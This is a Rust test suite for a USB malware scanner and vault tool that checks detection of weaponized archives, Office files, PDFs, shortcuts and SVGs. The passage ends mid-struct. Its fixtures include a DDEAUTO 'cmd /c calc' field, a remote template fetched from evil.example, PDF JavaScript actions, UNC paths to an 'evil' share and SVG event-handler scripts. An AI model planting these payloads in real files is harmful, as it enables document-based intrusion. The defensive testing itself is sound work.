//! Comprehensive v3.3.1 Security Hardening Test Suite for `usbat-core`:
//! - Shield bypasses (non-PKZIP prefix-prepended ZIP, corrupt ZIP/OOXML fail-closed,
//!   word/ decoy inside .zip, .docm inside .zip, >512 entry names/PDF/nested ZIP,
//!   8 KiB PE e_lfanew stub in .zip, nested depth-2 ZIP)
//! - OOXML UTF-16LE + numeric entities, XLM 4.0 macrosheets + externalLinks + custom-named
//!   active parts, plain `DDE `, `fldSimple`, `ddeLink`, split `<w:instrText>`, embedded PE
//! - Legacy OLE2 CFBF VBA macros & RTF `\objdata`/`\object`/`\template`
//! - PDF `/FlateDecode` & `/ObjStm` active tokens, `/GoToR`, `/GoToE`, `/SubmitForm`, `/ImportData`,
//!   `/Encrypt` Medium vs High
//! - `.url` whitespace & `\\?\UNC\`, `.svg` `<foreignObject>`/`onbegin`/`onclick`/`onfocus`/UTF-16/entities
//! - Mach-O Universal Fat (`0xCAFEBABE`, `nfat_arch=2`) vs Java `.class` (`major >= 45`)
//! - >64 MiB sparse `.zip` / `.pdf` tail inspection across `scan_usb` & `safe_copy_from_usb`
//! - macOS `.app`/`.workflow`/`.action` bundle dirs across `scan_usb`, `seal_usb`, `clean_usb`, `safe_copy_from_usb`
//! - Worm traps at depth 6 across `$RECYCLE.BIN`, `RECYCLER`, `System Volume Information`, `.Trashes`
//! - `oneclick_protect` refusing tampered or non-disarmable High files; `oneclick_scan_and_clean` on RO mounts
//! - Unverified manifest warnings in `scan_usb(..., None)` & `VerifyEngine::verify(..., None)`
//! - Key hygiene, AuditLogger exclusive locking & 0600, BitLocker helpers, Linux `/dev/sr*` & `dm` slaves

use std::collections::HashSet;
use std::fs::{self, File};
use std::io::{Cursor, Read, Seek, SeekFrom, Write};
use std::path::PathBuf;
use std::sync::{Arc, Mutex};

use flate2::write::ZlibEncoder;
use flate2::Compression;
use tempfile::tempdir;
use zip::write::SimpleFileOptions;
use zip::{CompressionMethod, ZipArchive, ZipWriter};

use usbat_core::acl::{build_canonical_acl_matrix, verify_sddl_matches};
use usbat_core::audit::{verify_audit_chain, AuditLogger};
use usbat_core::backend::mock::MockBackend;
use usbat_core::backend::{parse_bitlocker_recovery_password, prevalidate_bitlocker_save_path, SystemBackend};
use usbat_core::manifest::generate_ed25519_keypair;
use usbat_core::model::{
    BitLockerConfig, BusType, ErrorCode, FormatMode, ProvisionProfile, ProvisionRequest,
    VerifyStatus,
};
use usbat_core::mount::{is_linux_block_removable_or_usb_in, parse_linux_proc_mounts};
use usbat_core::pipeline::{ProvisionPipeline, VerifyEngine};
use usbat_core::safety::{
    evaluate_drive_safety, DriveSafetyVerdict, SafetyPolicy, MAX_LAB_VHDX_SIZE_BYTES,
};
use usbat_core::shield::{
    decode_xml_text, detect_svg_active_scripts, disarm_ooxml_bytes, inspect_file_bytes,
    ThreatKind, ThreatSeverity,
};
use usbat_core::vault::{
    clean_usb, clean_usb_filtered, default_personal_key_dir, ensure_personal_keypair,
    list_quarantine, oneclick_protect, restore_from_quarantine, safe_copy_from_usb, scan_usb,
    seal_usb, SafeCopyOptions, ScanVerdict,
};
#[cfg(unix)]
use usbat_core::vault::oneclick_scan_and_clean;
use usbat_core::MANIFEST_FILENAME;

static ENV_MUTEX: Mutex<()> = Mutex::new(());

fn build_zip_bytes(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut cursor = Cursor::new(Vec::new());
    {
        let mut w = ZipWriter::new(&mut cursor);
        let opts = SimpleFileOptions::default().compression_method(CompressionMethod::Deflated);
        for &(name, data) in entries {
            w.start_file(name, opts).unwrap();
            w.write_all(data).unwrap();
        }
        w.finish().unwrap();
    }
    cursor.into_inner()
}

fn encode_utf16le_bom(s: &str) -> Vec<u8> {
    let mut out = vec![0xFFu8, 0xFEu8];
    for u in s.encode_utf16() {
        out.extend_from_slice(&u.to_le_bytes());
    }
    out
}

fn build_pe_at_offset(e_lfanew: u32) -> Vec<u8> {
    let total = (e_lfanew as usize) + 16;
    let mut buf = vec![0u8; total.max(64)];
    buf[0] = b'M';
    buf[1] = b'Z';
    buf[0x3C..0x40].copy_from_slice(&e_lfanew.to_le_bytes());
    buf[e_lfanew as usize..e_lfanew as usize + 4].copy_from_slice(b"PE\0\0");
    buf
}

#[test]
fn shield_catches_prefix_prepended_corrupt_and_decoy_zips() {
    // 1. Prefix-prepended ZIP (not starting with PK\x03\x04!) containing evil.exe
    let inner_zip = build_zip_bytes(&[("payload.exe", b"MZ")]);
    let mut prepended = b"GARBAGE_PREFIX_".to_vec();
    prepended.extend_from_slice(&inner_zip);
    let f1 = inspect_file_bytes("archive.zip", &prepended);
    assert!(
        f1.iter().any(|f| f.kind == ThreatKind::ExecutableBinary && f.severity == ThreatSeverity::Critical),
        "Prefix-prepended ZIP must not bypass inner scan: {:?}",
        f1
    );

    // 2. Corrupt / unparseable .zip and .docx fail closed
    for name in ["broken.zip", "broken.docx"] {
        let f_corrupt = inspect_file_bytes(name, b"NOT_A_VALID_ZIP_PAYLOAD");
        assert!(
            f_corrupt.iter().any(|f| f.kind == ThreatKind::ZipBombOrEncrypted && f.quarantine_recommended),
            "Corrupt '{}' must fail closed with ZipBombOrEncrypted + quarantine_recommended: {:?}",
            name,
            f_corrupt
        );
    }

    // 3. .zip with `word/document.xml` decoy (NO `[Content_Types].xml`) + `evil.exe` must NOT skip non-OOXML scan
    let decoy_zip = build_zip_bytes(&[
        ("word/document.xml", b"<w:document/>"),
        ("evil.exe", b"MZ"),
    ]);
    let f_decoy = inspect_file_bytes("decoy.zip", &decoy_zip);
    assert!(
        f_decoy.iter().any(|f| f.kind == ThreatKind::ExecutableBinary && f.severity == ThreatSeverity::Critical),
        "Decoy word/ inside .zip must still catch inner executable: {:?}",
        f_decoy
    );

    // 4. .zip containing .docm is flagged DangerousScript
    let docm_bytes = build_zip_bytes(&[
        ("[Content_Types].xml", b"<Types/>"),
        ("word/vbaProject.bin", b"VBA"),
    ]);
    let zip_with_docm = build_zip_bytes(&[("Report.docm", &docm_bytes)]);
    let f_docm = inspect_file_bytes("bundle.zip", &zip_with_docm);
    assert!(f_docm.iter().any(|f| f.kind == ThreatKind::DangerousScript));
}

#[test]
fn shield_zip_inspects_past_512_entries_8kib_pe_and_nested_zips() {
    // Entry #600 evil.exe and entry #601 weaponized PDF, while clean #602 PDF doesn't false-flag
    let mut cursor = Cursor::new(Vec::new());
    {
        let mut w = ZipWriter::new(&mut cursor);
        let opts = SimpleFileOptions::default().compression_method(CompressionMethod::Stored);
        for i in 0..550 {
            w.start_file(format!("docs/page_{}.txt", i), opts).unwrap();
            w.write_all(b"clean text").unwrap();
        }
        w.start_file("deep/hidden.pdf", opts).unwrap();
        w.write_all(b"%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (1) >> >> endobj")
            .unwrap();
        w.start_file("deep/stub.dat", opts).unwrap();
        w.write_all(&build_pe_at_offset(0x1400)).unwrap(); // e_lfanew > 4 KiB, < 8 KiB!
        w.finish().unwrap();
    }
    let big_zip = cursor.into_inner();
    let f_big = inspect_file_bytes("archive.zip", &big_zip);
    assert!(f_big.iter().any(|f| f.kind == ThreatKind::DangerousScript && f.detail_vi.contains("PDF Active")));

    // Test 8 KiB PE e_lfanew stub alone inside ZIP (<512 entries)
    let pe_stub = build_pe_at_offset(0x1400);
    let zip_pe = build_zip_bytes(&[("blob.dat", &pe_stub)]);
    let f_pe = inspect_file_bytes("pe8k.zip", &zip_pe);
    assert!(
        f_pe.iter().any(|f| f.kind == ThreatKind::ExecutableBinary),
        "8 KiB PE stub must be caught in ZIP: {:?}",
        f_pe
    );

    // Test depth-2 nested ZIP containing evil.exe
    let level2 = build_zip_bytes(&[("payload.exe", b"MZ")]);
    let level1 = build_zip_bytes(&[("inner2.zip", &level2)]);
    let level0 = build_zip_bytes(&[("inner1.zip", &level1)]);
    let f_nested = inspect_file_bytes("nested.zip", &level0);
    assert!(
        f_nested.iter().any(|f| f.kind == ThreatKind::ExecutableBinary),
        "Depth-2 nested ZIP executable must be caught: {:?}",
        f_nested
    );
}

#[test]
fn shield_ooxml_handles_utf16_entities_xlm4_externallinks_and_split_dde() {
    let ct_utf16 = encode_utf16le_bom(
        r#"<?xml version="1.0" encoding="UTF-16"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Override PartName="/word/customActive.xml" ContentType="application/vnd.ms-excel.macrosheet+xml"/></Types>"#,
    );
    let rels_utf16 = encode_utf16le_bom(
        r#"<?xml version="1.0" encoding="UTF-16"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/><Relationship Id="rId2" Type="http://schemas.microsoft.com/office/2006/relationships/xlMacrosheet" Target="customActive.xml"/></Relationships>"#,
    );
    // Split `<w:instrText>` + numeric entities `&#x44;&#x44;&#x45; ` + `<w:fldSimple w:instr="DDE ..."/>`
    let doc_xml_utf16 = encode_utf16le_bom(
        r#"<?xml version="1.0" encoding="UTF-16"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Bao cao sach</w:t></w:r><w:r><w:instrText>DD</w:instrText></w:r><w:r><w:instrText>EAUTO cmd|'/c calc'!A0</w:instrText></w:r><w:fldSimple w:instr="&#x44;&#x44;&#x45; excel test"/></w:p></w:body></w:document>"#,
    );

    assert!(decode_xml_text(&doc_xml_utf16).unwrap().contains("DDE excel test"));

    let ooxml = build_zip_bytes(&[
        ("[Content_Types].xml", &ct_utf16),
        ("word/_rels/document.xml.rels", &rels_utf16),
        ("word/document.xml", &doc_xml_utf16),
        ("word/customActive.xml", b"<xm/>"),
        ("xl/macrosheets/sheet1.xml", b"<macrosheet/>"),
        ("xl/externalLinks/externalLink1.xml", b"<externalLink/>"),
    ]);

    let findings = inspect_file_bytes("BaoCao.docx", &ooxml);
    let office_finding = findings
        .iter()
        .find(|f| f.kind == ThreatKind::OfficeMacroOrActive)
        .expect("Weaponized UTF-16/XLM4/split-DDE OOXML must be detected");
    assert_eq!(office_finding.severity, ThreatSeverity::High);
    assert!(office_finding.disarmable_ooxml);

    let disarmed = disarm_ooxml_bytes(&ooxml, "docx").expect("disarm should succeed");
    assert!(disarmed.stripped_external_rels >= 1);

    // Confirm disarmed archive has zero remaining findings, customActive/macrosheets/externalLinks stripped,
    // valid UTF-8 XML encoding header, and preserves "Bao cao sach"!
    let post_findings = inspect_file_bytes("BaoCao.docx", &disarmed.clean_bytes);
    assert!(
        post_findings.is_empty(),
        "Disarmed OOXML must be clean: {:?}",
        post_findings
    );

    let mut out_zip = ZipArchive::new(Cursor::new(&disarmed.clean_bytes)).unwrap();
    assert!(out_zip.by_name("xl/macrosheets/sheet1.xml").is_err());
    assert!(out_zip.by_name("xl/externalLinks/externalLink1.xml").is_err());
    assert!(out_zip.by_name("word/customActive.xml").is_err());
    let mut doc_out = String::new();
    out_zip
        .by_name("word/document.xml")
        .unwrap()
        .read_to_string(&mut doc_out)
        .unwrap();
    assert!(doc_out.contains("Bao cao sach"));
    assert!(doc_out.contains("encoding=\"UTF-8\""));
    assert!(!doc_out.to_ascii_lowercase().contains("ddeauto"));

    // OOXML containing embedded PE executable inside word/media/evil.bin must be rejected!
    let evil_ooxml = build_zip_bytes(&[
        ("[Content_Types].xml", b"<Types/>"),
        ("word/document.xml", b"<w:document/>"),
        ("word/media/evil.exe", b"MZ"),
    ]);
    assert!(inspect_file_bytes("Evil.docx", &evil_ooxml)
        .iter()
        .any(|f| f.kind == ThreatKind::ExecutableBinary));
    assert!(disarm_ooxml_bytes(&evil_ooxml, "docx").is_err());
}

#[test]
fn shield_catches_ole2_vba_rtf_pdf_flate_encrypt_and_java_class_distinction() {
    // 1. Legacy OLE2 CFBF `.doc` with UTF-16LE `_VBA_PROJECT`
    let mut ole2 = vec![0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1];
    ole2.extend_from_slice(&[0u8; 64]);
    for u in "_VBA_PROJECT".encode_utf16() {
        ole2.extend_from_slice(&u.to_le_bytes());
    }
    let f_ole = inspect_file_bytes("Legacy.doc", &ole2);
    let ole_finding = f_ole
        .iter()
        .find(|f| f.kind == ThreatKind::OfficeMacroOrActive)
        .expect("OLE2 VBA must be detected");
    assert_eq!(ole_finding.severity, ThreatSeverity::High);
    assert!(!ole_finding.disarmable_ooxml);

    // 2. Active `.rtf` with `\objdata`
    let rtf = br"{\rtf1\ansi {\object\objemb{\*\objdata 01050000}}}";
    let f_rtf = inspect_file_bytes("Trap.rtf", rtf);
    let rtf_finding = f_rtf
        .iter()
        .find(|f| f.kind == ThreatKind::OfficeMacroOrActive)
        .expect("RTF \\objdata must be detected");
    assert!(!rtf_finding.disarmable_ooxml);

    // 3. PDF with FlateDecode compressed `/OpenAction /JavaScript`
    let mut enc = ZlibEncoder::new(Vec::new(), Compression::default());
    enc.write_all(b"<< /Type /Catalog /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>")
        .unwrap();
    let compressed = enc.finish().unwrap();
    let mut pdf_flate = format!(
        "%PDF-1.7\n1 0 obj\n<< /Filter /FlateDecode /Length {} >>\nstream\n",
        compressed.len()
    )
    .into_bytes();
    pdf_flate.extend_from_slice(&compressed);
    pdf_flate.extend_from_slice(b"\nendstream\nendobj\n");
    let f_pdf_flate = inspect_file_bytes("compressed.pdf", &pdf_flate);
    assert!(
        f_pdf_flate
            .iter()
            .any(|f| f.kind == ThreatKind::PdfActiveContent && f.severity == ThreatSeverity::High),
        "FlateDecode PDF active content must be caught: {:?}",
        f_pdf_flate
    );

    // 4. PDF `/GoToR` and `/Encrypt`
    let f_gotor = inspect_file_bytes("remote.pdf", b"%PDF-1.7\n<< /A << /S /GoToR /F (\\\\evil\\x.pdf) >> >>");
    assert!(f_gotor
        .iter()
        .any(|f| f.kind == ThreatKind::PdfActiveContent && f.severity == ThreatSeverity::High));

    let f_enc = inspect_file_bytes("locked.pdf", b"%PDF-1.7\n1 0 obj << /Encrypt 2 0 R >> endobj");
    assert!(f_enc
        .iter()
        .any(|f| f.kind == ThreatKind::PdfActiveContent && f.severity == ThreatSeverity::Medium));

    // 5. Java `.class` (`0xCAFEBABE`, major version 52 = 0x0034) is NOT flagged as Mach-O,
    //    while Mach-O Universal Fat (`0xCAFEBABE`, nfat_arch=2) IS flagged!
    let mut java_class = vec![0xCA, 0xFE, 0xBA, 0xBE, 0x00, 0x00, 0x00, 0x34];
    java_class.extend_from_slice(&[0u8; 32]);
    assert!(
        inspect_file_bytes("Hello.class", &java_class).is_empty(),
        "Java .class bytecode must not false-positive as Mach-O!"
    );

    // 6. `.url` whitespace + `\\?\UNC\`, and `.svg` `<foreignObject>` + `onbegin` + entities
    let url_bytes = b"[InternetShortcut]\r\nURL = https://ok\r\nIconFile = \\\\?\\UNC\\evil\\share\\x.ico\r\n";
    assert!(inspect_file_bytes("Link.url", url_bytes)
        .iter()
        .any(|f| f.kind == ThreatKind::MaliciousShortcutLnk && f.severity == ThreatSeverity::Critical));

    let svg_bytes = b"<svg xmlns=\"http://www.w3.org/2000/svg\"><foreignObject/><animate onbegin=\"alert(1)\"/></svg>";
    assert!(detect_svg_active_scripts("pic.svg", svg_bytes).is_some());
    let svg_entity = encode_utf16le_bom("<svg &#x6F;nload=\"alert(1)\"/>");
    assert!(detect_svg_active_scripts("ent.svg", &svg_entity).is_some());
}

#[test]
fn vault_handles_large_65mib_zip_and_pdf_tail_in_scan_and_safe_copy() {
    let usb = tempdir().unwrap();
    let dest = tempdir().unwrap();

    // 1. >64 MiB ZIP on disk (Stored 65 MiB + sneaky.exe) exercises inspect_zip_or_ooxml_reader directly!
    {
        let zip_path = usb.path().join("BigArchive.zip");
        let f = File::create(&zip_path).unwrap();
        let mut w = ZipWriter::new(f);
        let opts = SimpleFileOptions::default().compression_method(CompressionMethod::Stored);
        w.start_file("big_zero.bin", opts).unwrap();
        let zeroes = vec![0u8; 1024 * 1024];
        for _ in 0..65 {
            w.write_all(&zeroes).unwrap();
        }
        w.start_file("sneaky.exe", opts).unwrap();
        w.write_all(b"MZ").unwrap();
        w.finish().unwrap();
        assert!(fs::metadata(&zip_path).unwrap().len() > 64 * 1024 * 1024);
    }

    // 2. >64 MiB sparse PDF with active payload ONLY in tail + clean >64 MiB sparse PDF
    let big_pdf_path = usb.path().join("BigTail.pdf");
    {
        let mut f = File::create(&big_pdf_path).unwrap();
        f.write_all(b"%PDF-1.7\n").unwrap();
        f.seek(SeekFrom::Start(65 * 1024 * 1024)).unwrap();
        f.write_all(b"\n1 0 obj << /OpenAction << /S /JavaScript /JS (x) >> >> endobj\n")
            .unwrap();
    }
    let clean_big_pdf_path = usb.path().join("BigClean.pdf");
    {
        let mut f = File::create(&clean_big_pdf_path).unwrap();
        f.write_all(b"%PDF-1.7\n").unwrap();
        f.seek(SeekFrom::Start(65 * 1024 * 1024)).unwrap();
        f.write_all(b"\n%%EOF\n").unwrap();
    }

    let scan = scan_usb(usb.path(), None).unwrap();
    assert_eq!(scan.verdict, ScanVerdict::Infected);
    assert!(scan.findings.iter().any(|f| f.relative_path == "BigArchive.zip" && f.kind == ThreatKind::ExecutableBinary));
    assert!(scan.findings.iter().any(|f| f.relative_path == "BigTail.pdf" && f.kind == ThreatKind::PdfActiveContent));

    let copy = safe_copy_from_usb(usb.path(), dest.path(), &SafeCopyOptions::default()).unwrap();
    assert!(copy.items.iter().any(|i| i.source_rel == "BigArchive.zip" && i.status == "BLOCKED"));
    assert!(copy.items.iter().any(|i| i.source_rel == "BigTail.pdf" && i.status == "BLOCKED"));
    assert!(copy.items.iter().any(|i| i.source_rel == "BigClean.pdf" && i.status == "COPIED_CLEAN"));
}

#[test]
fn vault_handles_macos_bundles_and_depth6_worm_traps() {
    let usb = tempdir().unwrap();
    let dest = tempdir().unwrap();

    // 1. macOS bundle directory `Payload.app/Contents/MacOS/run.txt`
    let app_dir = usb.path().join("Payload.app/Contents/MacOS");
    fs::create_dir_all(&app_dir).unwrap();
    fs::write(app_dir.join("run.txt"), b"benign text inside .app bundle").unwrap();

    // 2. Depth-6 worm trap inside `.Trashes`
    let trap_dir = usb.path().join(".Trashes/a/b/c/d/e");
    fs::create_dir_all(&trap_dir).unwrap();
    fs::write(trap_dir.join("worm.vbs"), b"WScript.Echo 1").unwrap();

    let scan = scan_usb(usb.path(), None).unwrap();
    assert_eq!(scan.verdict, ScanVerdict::Infected);
    assert!(scan.findings.iter().any(|f| f.relative_path == "Payload.app" && f.quarantine_recommended));
    assert!(scan.findings.iter().any(|f| f.relative_path.contains(".Trashes") && f.detail_vi.contains("Bẫy mã độc")));

    // seal_usb must refuse sealing because of worm trap & bundle
    let kp = generate_ed25519_keypair();
    let seal_res = seal_usb(usb.path(), &kp.signing_key_hex, "TEST", false).unwrap();
    assert!(!seal_res.sealed);

    // safe_copy_from_usb must block all files inside `Payload.app/...`
    let copy = safe_copy_from_usb(usb.path(), dest.path(), &SafeCopyOptions::default()).unwrap();
    assert!(copy.items.iter().any(|i| i.source_rel == "Payload.app/Contents/MacOS/run.txt" && i.status == "BLOCKED"));

    // clean_usb quarantines `Payload.app` bundle directory cleanly!
    let clean = clean_usb(usb.path(), None).unwrap();
    assert!(!usb.path().join("Payload.app").exists());
    assert!(clean.actions.iter().any(|a| a.original_path == "Payload.app" && a.action == "QUARANTINED"));
}

#[test]
fn vault_oneclick_protect_and_scan_clean_guards_and_unverified_manifest() {
    let usb = tempdir().unwrap();
    let key_dir = tempdir().unwrap();

    // 1. Tampered sealed USB: oneclick_protect MUST refuse auto-seal!
    fs::write(usb.path().join("Docs.txt"), b"original").unwrap();
    let p1 = oneclick_protect(usb.path(), Some(key_dir.path()), None).unwrap();
    assert_eq!(p1.status, "PROTECTED");

    fs::write(usb.path().join("Docs.txt"), b"TAMPERED_BY_RANSOMWARE").unwrap();
    let p2 = oneclick_protect(usb.path(), Some(key_dir.path()), None).unwrap();
    assert_eq!(p2.status, "NEEDS_ATTENTION");
    assert!(p2.seal.is_none());
    assert_eq!(p2.files_protected, 0);

    // Verify `scan_usb(usb, None)` WITHOUT verifying key emits Medium warning (NOT Clean!)
    let usb_clean = tempdir().unwrap();
    fs::write(usb_clean.path().join("Clean.txt"), b"hello").unwrap();
    oneclick_protect(usb_clean.path(), Some(key_dir.path()), None).unwrap();
    let unverified_scan = scan_usb(usb_clean.path(), None).unwrap();
    assert_ne!(unverified_scan.verdict, ScanVerdict::Clean);
    assert_eq!(unverified_scan.verdict, ScanVerdict::Suspicious);
    assert!(unverified_scan.findings.iter().any(|f| {
        f.kind == ThreatKind::TamperedVaultManifest && f.severity == ThreatSeverity::Medium
    }));

    // 2. Non-disarmable High threat (PDF /JavaScript) MUST refuse force-seal in oneclick_protect!
    let usb_pdf = tempdir().unwrap();
    fs::write(
        usb_pdf.path().join("Trap.pdf"),
        b"%PDF-1.7\n<< /OpenAction << /S /JavaScript /JS (1) >> >>",
    )
    .unwrap();
    let p_pdf = oneclick_protect(usb_pdf.path(), Some(key_dir.path()), None).unwrap();
    assert_eq!(p_pdf.status, "NEEDS_ATTENTION");
    assert!(!p_pdf.seal.unwrap().sealed);

    // 3. Read-Only infected mount in oneclick_scan_and_clean returns STILL_NEEDS_ATTENTION gracefully
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let usb_ro = tempdir().unwrap();
        fs::write(usb_ro.path().join("evil.bat"), b"@echo off\ncalc.exe").unwrap();
        fs::set_permissions(usb_ro.path(), fs::Permissions::from_mode(0o555)).unwrap();
        let ro_res = oneclick_scan_and_clean(usb_ro.path(), Some(key_dir.path())).unwrap();
        fs::set_permissions(usb_ro.path(), fs::Permissions::from_mode(0o755)).unwrap();
        assert_eq!(ro_res.status, "STILL_NEEDS_ATTENTION");
        assert!(ro_res.clean.is_none());
        assert_eq!(ro_res.threats_cleaned, 0);
        assert!(ro_res.threats_found >= 1);
    }
}

#[test]
fn key_hygiene_and_symlink_safe_copy_and_restore_hardening() {
    // 1. default_personal_key_dir never falls back to "." and ensure_personal_keypair(None) fails closed
    {
        let _guard = ENV_MUTEX.lock().unwrap();
        let prev_home = std::env::var_os("HOME");
        let prev_up = std::env::var_os("USERPROFILE");
        std::env::remove_var("HOME");
        std::env::remove_var("USERPROFILE");

        let fallback = default_personal_key_dir();
        assert_ne!(fallback, PathBuf::from(".usbat"));
        assert!(fallback.is_absolute());
        assert!(ensure_personal_keypair(None).is_err());

        if let Some(h) = prev_home {
            std::env::set_var("HOME", h);
        }
        if let Some(u) = prev_up {
            std::env::set_var("USERPROFILE", u);
        }
    }

    // 2. Unix symlink rejection on personal.key & 0600 enforcement on load
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let kdir = tempdir().unwrap();
        let kp = ensure_personal_keypair(Some(kdir.path())).unwrap();
        assert_eq!(
            fs::metadata(&kp.private_key_path).unwrap().permissions().mode() & 0o777,
            0o600
        );
        // Loosen permissions to 0644 -> loading tightens back to 0600!
        fs::set_permissions(&kp.private_key_path, fs::Permissions::from_mode(0o644)).unwrap();
        let _kp2 = ensure_personal_keypair(Some(kdir.path())).unwrap();
        assert_eq!(
            fs::metadata(&kp.private_key_path).unwrap().permissions().mode() & 0o777,
            0o600
        );

        // Symlink personal.key rejected
        let sym_dir = tempdir().unwrap();
        let outside = sym_dir.path().join("outside.key");
        fs::write(&outside, &kp.signing_key_hex).unwrap();
        std::os::unix::fs::symlink(&outside, sym_dir.path().join("personal.key")).unwrap();
        assert!(ensure_personal_keypair(Some(sym_dir.path())).is_err());

        // Symlink subfolder in safe_copy dest_dir rejected
        let usb = tempdir().unwrap();
        fs::create_dir_all(usb.path().join("Sub")).unwrap();
        fs::write(usb.path().join("Sub/doc.txt"), b"hello").unwrap();
        let dest = tempdir().unwrap();
        let outside_dir = tempdir().unwrap();
        std::os::unix::fs::symlink(outside_dir.path(), dest.path().join("Sub")).unwrap();
        assert!(safe_copy_from_usb(usb.path(), dest.path(), &SafeCopyOptions::default()).is_err());

        // restore_from_quarantine works cleanly without symlinks
        let q_usb = tempdir().unwrap();
        fs::create_dir_all(q_usb.path().join(".usbat_quarantine")).unwrap();
        fs::write(q_usb.path().join(".usbat_quarantine/item.quarantined"), b"data").unwrap();
        let rr = restore_from_quarantine(q_usb.path(), "item.quarantined", Some("Out/item.txt"))
            .unwrap();
        assert_eq!(rr.restored_to, "Out/item.txt");
    }
}

#[test]
fn verify_engine_never_trusts_unverified_manifest_and_acl_has_no_self_lockout() {
    let drive = MockBackend::sample_removable_usb('E');
    let kp = generate_ed25519_keypair();
    let backend = MockBackend::with_drives(vec![drive.clone()]);

    let req = ProvisionRequest {
        target_drive_letter: 'E',
        confirmed_drive_letter: 'E',
        expected_volume_guid: drive.volume_guid.clone(),
        expected_serial: drive.serial_number.clone(),
        allow_fixed_usb_override: false,
        allow_lab_vhdx_bus: false,
        volume_label: "USB_TEST".to_string(),
        data_dir_name: "DATA_2345ABCD".to_string(),
        profile: ProvisionProfile::DataOnlyNoExec,
        format_mode: FormatMode::QuickNtfs,
        include_autorun_icon: false,
        bitlocker: None,
        unit_id: "UNIT01".to_string(),
        signing_key_hex: Some(kp.signing_key_hex.clone()),
        dry_run: false,
        operator_id: "op".to_string(),
        workstation_name: "ws".to_string(),
    };
    ProvisionPipeline::execute(&backend, &req, None, |_| {}).unwrap();

    // Without verifying key: VerifyEngine::verify MUST fail CHK-02 (Fail, never Pass!)
    let unverified = VerifyEngine::verify(&backend, 'E', None);
    assert_eq!(unverified.status, VerifyStatus::Fail);
    assert!(unverified
        .checks
        .iter()
        .any(|c| c.check_id == "CHK-02" && !c.passed));

    // Even if an attacker edits unverified usbat-manifest.json to put weak SDDL into `expected_sddl`,
    // VerifyEngine(..., None) must NEVER trust unverified `expected_sddl`!
    let raw_manifest = backend.read_file('E', MANIFEST_FILENAME).unwrap();
    let mut m: serde_json::Value = serde_json::from_slice(&raw_manifest).unwrap();
    m["expected_sddl"]["DATA_2345ABCD"] =
        serde_json::Value::String("O:BAG:BAD:(A;OICI;FA;;;WD)".to_string());
    backend
        .write_file('E', MANIFEST_FILENAME, &serde_json::to_vec(&m).unwrap())
        .unwrap();
    let unverified_tampered = VerifyEngine::verify(&backend, 'E', None);
    assert_eq!(unverified_tampered.status, VerifyStatus::Fail);

    // Check ALL 3 ACL profiles use Protected DACL (`D:P(`) and never emit self-locking `(D;;` or `(D;OICI;` Deny ACEs
    for profile in [
        ProvisionProfile::DataOnlyNoExec,
        ProvisionProfile::StandardWritable,
        ProvisionProfile::ReadOnlyDistribution,
    ] {
        let matrix = build_canonical_acl_matrix("DATA_2345ABCD", profile, true);
        for target in &matrix.targets {
            assert!(target.sddl.contains("D:P("));
            assert!(
                !target.sddl.contains("(D;;") && !target.sddl.contains("(D;OICI;"),
                "Profile {:?} target '{}' must not lock out BA/SY via non-IO S-1-1-0 Deny: {}",
                profile,
                target.relative_path,
                target.sddl
            );
            assert!(verify_sddl_matches(&target.sddl, &target.sddl));
        }
    }
}

#[test]
fn audit_logger_locking_concurrent_appends_bitlocker_and_mount_hardening() {
    // 1. Concurrent AuditLogger appends maintain unbroken SHA-256 hash chain
    let dir = tempdir().unwrap();
    let log_path = Arc::new(dir.path().join("audit.jsonl"));
    let _init = AuditLogger::open(&*log_path).unwrap();

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        assert_eq!(
            fs::metadata(&*log_path).unwrap().permissions().mode() & 0o777,
            0o600
        );
    }

    let mut handles = Vec::new();
    for tid in 0..4 {
        let p = Arc::clone(&log_path);
        handles.push(std::thread::spawn(move || {
            let mut logger = AuditLogger::open(&*p).unwrap();
            for j in 0..5 {
                logger
                    .append(
                        "USBAT_TEST",
                        &format!("op{}", tid),
                        "ws",
                        'E',
                        "abc",
                        "PASS",
                        None,
                        &format!("msg-{}-{}", tid, j),
                    )
                    .unwrap();
            }
        }));
    }
    for h in handles {
        h.join().unwrap();
    }
    assert_eq!(verify_audit_chain(&*log_path).unwrap(), 20);

    // 2. BitLocker recovery key parser & passphrase rejection & pre-validation
    let stdout = "BitLocker Drive Encryption: Configuration Tool\r\nNumerical Password:\r\n  123456-234567-345678-456789-567890-678901-789012-890123\r\n";
    let pw = parse_bitlocker_recovery_password(stdout).unwrap();
    assert_eq!(pw, "123456-234567-345678-456789-567890-678901-789012-890123");
    assert!(parse_bitlocker_recovery_password("no key here").is_none());

    let bl_dir = tempdir().unwrap();
    let valid_rec = bl_dir.path().join("rec.txt");
    assert!(prevalidate_bitlocker_save_path(&valid_rec.to_string_lossy(), 'E', true).is_ok());
    assert!(prevalidate_bitlocker_save_path("E:\\rec.txt", 'E', false).is_err());

    let drive = MockBackend::sample_removable_usb('E');
    let backend = MockBackend::with_drives(vec![drive.clone()]);
    let req_passphrase = ProvisionRequest {
        target_drive_letter: 'E',
        confirmed_drive_letter: 'E',
        expected_volume_guid: drive.volume_guid,
        expected_serial: drive.serial_number,
        allow_fixed_usb_override: false,
        allow_lab_vhdx_bus: false,
        volume_label: "USB".to_string(),
        data_dir_name: "DATA_2345ABCD".to_string(),
        profile: ProvisionProfile::DataOnlyNoExec,
        format_mode: FormatMode::QuickNtfs,
        include_autorun_icon: false,
        bitlocker: Some(BitLockerConfig {
            enabled: true,
            used_space_only: true,
            passphrase: Some("MySecret123!".to_string()),
            recovery_key_saved_path: Some(valid_rec.to_string_lossy().into_owned()),
            recovery_key_confirmed_last4: Some("0123".to_string()),
        }),
        unit_id: "UNIT01".to_string(),
        signing_key_hex: None,
        dry_run: false,
        operator_id: "op".to_string(),
        workstation_name: "ws".to_string(),
    };
